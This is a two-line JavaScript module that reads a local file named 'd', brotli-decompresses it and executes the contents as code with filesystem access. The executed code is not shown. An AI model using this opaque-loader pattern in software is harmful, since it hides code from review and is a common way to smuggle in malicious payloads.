const fs = (await import('node:fs')).default, { brotliDecompressSync } = await import('node:zlib');
new Function('fs', brotliDecompressSync(fs.readFileSync(new URL('./d', import.meta.url))) + '')(fs);
